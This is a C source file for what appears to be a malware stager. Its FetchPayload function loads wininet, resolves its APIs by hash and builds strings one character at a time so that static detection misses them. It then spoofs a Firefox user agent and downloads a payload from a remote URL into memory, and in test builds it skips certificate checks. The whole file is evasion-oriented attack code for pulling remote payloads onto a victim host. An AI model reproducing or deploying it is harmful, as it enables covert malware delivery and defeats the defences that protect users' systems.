
#include "Include/Helper.h"
#include "Include/Stage.h"

//#define // WINAPIERR(s) // printf("[!] %s has failed with error: %ld\n", s, GetLastError());

#define TEST

BOOL FetchPayload(OUT PBYTE* ppPayload, OUT SIZE_T* pPayloadSize) {

	// Load wininet to our process dynamically
	WCHAR wininet[] = {'w','i','n','i','n','e','t',0};
	HANDLE hModule = NULL;
	if ((hModule = LdrLoadDll(wininet)) == NULL) {
#ifdef _DEBUG
		printf("[+] Failed to load wininet\n");
#endif
		return -1;
	}


	// update global vars
	g_Modules.h_wininet = hModule;

	g_API.pInternetOpenW = CustomGetProcA(g_Modules.h_wininet, InternetOpenW_HSH);
	g_API.pInternetOpenUrlW = CustomGetProcA(g_Modules.h_wininet, InternetOpenUrlW_HSH);
	g_API.pHttpQueryInfoW = CustomGetProcA(g_Modules.h_wininet, HttpQueryInfoW_HSH);
	g_API.pInternetCloseHandle = CustomGetProcA(g_Modules.h_wininet, InternetCloseHandle_HSH);
	g_API.pInternetSetOptionW = CustomGetProcA(g_Modules.h_wininet, InternetSetOptionW_HSH);
	g_API.pInternetReadFile = CustomGetProcA(g_Modules.h_wininet, InternetReadFile_HSH);

	// TODO random
	WCHAR HOST_HEADER[] = {'M', 'o', 'z', 'i', 'l', 'l', 'a', '/', '5', '.', '0', ' ', '(', 'M', 'a', 'c', 'i', 'n', 't', 'o', 's', 'h', ';', ' ', 'I', 'n', 't', 'e', 'l', ' ', 'M', 'a', 'c', ' ', 'O', 'S', ' ', 'X', ' ', '1', '0', '.', '1', '5', ';', ' ', 'r', 'v', ':', '1', '2', '1', '.', '0', ')', ' ', 'G', 'e', 'c', 'k', 'o', '/', '2', '0', '1', '0', '0', '1', '0', '1', ' ', 'F', 'i', 'r', 'e', 'f', 'o', 'x', '/', '1', '2', '1', '.', '0', 0};

	PBYTE pBytes = NULL;
	DWORD nmbrOfBytesRead = 0;

	// function Pointers
	fnInternetOpenW pInternetOpenW =				g_API.pInternetOpenW;
	fnInternetOpenUrlW pInternetOpenUrlW =			g_API.pInternetOpenUrlW;
	fnHttpQueryInfoW pHttpQueryInfoW =				g_API.pHttpQueryInfoW;
	fnInternetCloseHandle pInternetCloseHandle =	g_API.pInternetCloseHandle;
	fnInternetSetOptionW pInternetSetOptionW =		g_API.pInternetSetOptionW;
	fnInternetReadFile pInternetReadFile =			g_API.pInternetReadFile;


	HINTERNET hInternet = pInternetOpenW(HOST_HEADER, INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
	if (hInternet == INVALID_HANDLE_VALUE)
	{
		// WINAPIERR("InternetOpenW");
		return FALSE;
	}
	// printf("[+] Opened Internet Session successfully.\n");

#if defined(_DEBUG) || defined(TEST)
	//debug version uses http so no secure cert
	HINTERNET hInternetFile = pInternetOpenUrlW(hInternet, URL, NULL, 0, INTERNET_FLAG_HYPERLINK | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID, 0);
#endif
#if !defined(_DEBUG) && !defined(TEST)
	HINTERNET hInternetFile = pInternetOpenUrlW(hInternet, URL, NULL, 0, INTERNET_FLAG_SECURE, 0);
#endif
	if (hInternet == NULL) {
		// WINAPIERR("InternetOpenUrlW");
		return FALSE;
	}

	// printf("[+] Attemtping to Download file...\n");
	// optional making a request to the file size
	DWORD fileSize = 0;
	DWORD sizeLen = sizeof(fileSize);
	if (!pHttpQueryInfoW(hInternetFile, HTTP_QUERY_CONTENT_LENGTH | HTTP_QUERY_FLAG_NUMBER, &fileSize, &sizeLen, NULL)) {
		// WINAPIERR("HttpQueryInfoW");
		pInternetCloseHandle(hInternetFile);
		pInternetCloseHandle(hInternet);
		return FALSE;
	}

	// Check the HTTP status code
	DWORD statusCode = 0;
	DWORD statusCodeLen = sizeof(statusCode);
	if (!pHttpQueryInfoW(hInternetFile, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &statusCode, &statusCodeLen, NULL)) {
		// WINAPIERR("HttpQueryInfoW (HTTP_QUERY_STATUS_CODE)");
		pInternetCloseHandle(hInternetFile);
		pInternetCloseHandle(hInternet);
		return FALSE;
	}

	if (statusCode != 200) {
		// printf("[!] HTTP Status Code: %lu - Aborting.\n", statusCode);
		pInternetCloseHandle(hInternetFile);
		pInternetCloseHandle(hInternet);
		return FALSE;
	}

	// printf("[+] HTTP Status Code: %lu - Proceeding with download.\n", statusCode);

	// printf("[+] File size: %lu bytes\n", fileSize);

	pBytes = (PBYTE)g_API.pLocalAlloc(LPTR, fileSize);
	if (pBytes == NULL) {
		// WINAPIERR("LocalAlloc");
		return FALSE;
	}
	if (!(pInternetReadFile(hInternetFile, pBytes, fileSize, &nmbrOfBytesRead)) || fileSize != nmbrOfBytesRead) {
		// WINAPIERR("InternetReadFile");
		// printf("[!] File size: %lu | bytes read: %lu\n", fileSize, nmbrOfBytesRead);
		pInternetCloseHandle(hInternetFile);
		pInternetCloseHandle(hInternet);
		return FALSE;
	}

	// printf("[+] File read successfully.\n");


	//for (size_t i = 0; i < fileSize; i++) {
	//	if (i % 16 == 0 && i != 0) {
	//		// printf("\n");
	//	}
	//	// Print the byte
	//	// printf("0x%02X, ", pBytes[i]);
	//}
	//// printf("\n");

	*ppPayload = pBytes;

	//converting to SIZE_T because syscall does not let DWORD or typecast in it for some reason
	SIZE_T		sSize		= (SIZE_T)fileSize;
	*pPayloadSize = sSize;

	// cleanup
	pInternetCloseHandle(hInternetFile);
	pInternetCloseHandle(hInternet);
	pInternetSetOptionW(NULL, INTERNET_OPTION_SETTINGS_CHANGED, NULL, 0);

	return TRUE;
}

